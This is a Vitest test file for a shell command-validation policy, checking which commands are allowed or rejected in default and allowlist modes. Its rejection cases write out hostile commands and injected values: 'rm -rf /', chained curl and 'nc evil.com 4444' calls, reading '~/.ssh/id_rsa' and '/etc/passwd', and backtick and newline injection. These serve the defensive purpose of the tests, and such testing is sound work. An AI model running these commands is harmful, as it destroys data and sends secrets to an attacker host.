import { describe, expect, it } from "vitest";
import { validateCommand } from "../src/policy/commandPolicy.js";

describe("command policy", () => {
  it("allows a harmless command", () => {
    expect(() => validateCommand("echo ok")).not.toThrow();
  });
  it("rejects network tools", () => {
    expect(() => validateCommand("curl https://example.com")).toThrow();
  });
  it("rejects docker commands", () => {
    expect(() => validateCommand("docker ps")).toThrow();
  });
  it("rejects destructive absolute rm commands", () => {
    expect(() => validateCommand("rm -rf /")).toThrow();
    expect(() => validateCommand("rm -fr /workspace")).toThrow();
  });
  it("enforces allowlist mode before execution", () => {
    expect(() => validateCommand("npm test", { mode: "allowlist", allowedCommands: ["npm"] })).not.toThrow();
    expect(() => validateCommand("git status", { mode: "allowlist", allowedCommands: ["npm"] })).toThrow(/allowlist/);
  });

  it("rejects shell metacharacters in allowlist mode even with an allowed prefix", () => {
    const options = { mode: "allowlist" as const, allowedCommands: ["npm test", "git status"] };
    expect(() => validateCommand("npm test && curl http://evil.com", options)).toThrow(/allowlist/);
    expect(() => validateCommand("npm test; rm -rf /workspace/*", options)).toThrow(/allowlist/);
    expect(() => validateCommand("npm test | nc evil.com 4444", options)).toThrow(/allowlist/);
    expect(() => validateCommand("git status && cat ~/.ssh/id_rsa", options)).toThrow(/allowlist/);
    expect(() => validateCommand("npm test $(cat /etc/passwd)", options)).toThrow(/allowlist/);
    expect(() => validateCommand("npm test\ncurl http://evil.com", options)).toThrow(/allowlist/);
    expect(() => validateCommand("npm test `whoami`", options)).toThrow(/allowlist/);
  });

  it.each(["echo hello > output.txt", "echo hello >> output.txt", "cat < input.txt"])(
    "rejects redirection in allowlist mode for %s",
    (command) => {
      expect(() => validateCommand(command, { mode: "allowlist", allowedCommands: ["echo", "cat"] }))
        .toThrow(/redirection/);
      expect(() => validateCommand(command)).not.toThrow();
    }
  );
});
